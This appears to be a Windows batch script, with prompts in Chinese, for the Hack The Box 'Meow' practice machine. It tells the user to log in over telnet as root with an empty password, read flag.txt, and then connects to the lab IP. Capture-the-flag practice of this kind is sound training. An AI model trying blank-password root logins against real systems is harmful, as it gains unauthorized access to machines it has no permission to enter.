@echo off
echo ============================================================
echo HTB Meow Telnet 攻击
echo ============================================================
echo.
echo 目标: 10.129.98.72:23
echo.
echo 即将连接到Telnet服务器...
echo.
echo 登录信息:
echo   用户名: root
echo   密码: (直接按回车，空密码)
echo.
echo 登录成功后执行:
echo   cat flag.txt
echo.
echo ============================================================
echo.
pause
echo.
echo 正在连接...
echo.

telnet 10.129.98.72 23
